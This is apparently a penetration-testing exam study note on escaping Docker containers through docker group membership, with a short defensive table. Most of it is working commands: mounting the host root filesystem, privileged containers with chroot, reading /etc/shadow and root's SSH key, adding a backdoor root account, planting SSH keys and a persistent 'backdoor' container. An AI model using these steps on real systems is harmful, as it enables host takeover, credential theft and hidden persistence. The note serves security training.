```markdown
---
tags:
  - cpts
  - penetration-testing
  - "docker-container-escape"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Docker Container Escape

> **🎯 Objective:** Understand and exploit vulnerabilities in Docker container environments to gain access to the host system.

---

## 📋 Overview

Docker group membership provides equivalent root access to the host filesystem through container mounting and privileged container execution. This allows an attacker to bypass isolation mechanisms and escalate privileges on the underlying host system.

**Key Concepts:**
- Docker Group Membership
- Privileged Containers
- Host Filesystem Mounting

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check if user is in docker group
id | grep docker
groups | grep docker

# Example output:
# uid=1000(user) gid=1000(user) groups=1000(user),999(docker)
```

### Service-Specific Enumeration
```bash
# Check if Docker is running
systemctl status docker
docker --version
docker ps
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| User in Docker group | Full access to host filesystem | High |
| Privileged containers running | Bypasses security features | Critical |
| Host filesystem mounted inside container | Direct root access on host | Critical |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Mount Host Filesystem
```bash
# Mount host root directory
docker run -v /:/mnt -it ubuntu

# Inside container, access host filesystem
cd /mnt/root  # Host root directory
cat /mnt/etc/shadow  # Host shadow file
```

### Attack Vector 2: Privileged Container
```bash
# Run privileged container with host access
docker run --privileged -v /:/hostfs -it ubuntu bash

# Change root to host filesystem
chroot /hostfs

# Now operating on host system as root
id  # Should show uid=0(root)
```

### Attack Vector 3: Direct Host Shell
```bash
# Run container with host PID namespace and mount
docker run -it --pid=host --net=host --privileged -v /:/host ubuntu bash

# Access host filesystem
chroot /host
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Inside container with host mount
cd /mnt  # or /hostfs depending on mount

# Read sensitive files
cat /mnt/etc/shadow
cat /mnt/root/.ssh/id_rsa

# Create backdoor user
echo 'backdoor:$6$salt$hash:0:0:root:/root:/bin/bash' >> /mnt/etc/passwd

# SSH key persistence
mkdir -p /mnt/root/.ssh
echo "ssh-rsa AAAA..." >> /mnt/root/.ssh/authorized_keys

# Copy important files
cp /mnt/etc/shadow /tmp/shadow_backup
tar czf /tmp/host_data.tar.gz /mnt/root/
```

### Persistence & Lateral Movement
```bash
# Create persistent backdoor container
docker run -d --name backdoor -v /:/host --privileged ubuntu tail -f /dev/null

# Access anytime
docker exec -it backdoor bash
chroot /host
```

---

## 🗺️ Exam Mental Model

```text
Docker Container Escape
├── Group Membership Check
│   ├── id | grep docker
│   └── groups | grep docker
├── Service Status
│   ├── systemctl status docker
│   └── docker --version
└── Exploitation Methods
    ├── Mount Host Filesystem
    │   └── docker run -v /:/mnt -it ubuntu
    ├── Privileged Container
    │   └── docker run --privileged -v /:/hostfs -it ubuntu bash
    └── Direct Host Shell
        └── docker run -it --pid=host --net=host --privileged -v /:/host ubuntu bash
```

> [!SUCCESS] Docker Container Escape Rule of Thumb
> If a user is in the Docker group, they can mount the host filesystem and gain root access.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| User in Docker group | Check for unauthorized users in docker group | Remove non-admin users from docker group |
| Privileged containers running | Monitor container creation with `docker ps -a` | Use rootless Docker or restrict privileged container usage |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Users in the Docker group can mount the host filesystem and gain full access.
> 2. Privileged containers bypass security features, allowing direct root access to the host system.
> 3. Always verify Docker service status and user permissions before attempting exploitation.

---

## 🔗 Related Topics

- [[docker-hardening]]
- [[container-security]]
- [[linux-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: {{HTB_ROOM}}
- [ ] CTF Challenge: {{CTF_CHALLENGE}}
- [ ] Reproduce exploit manually without tools
```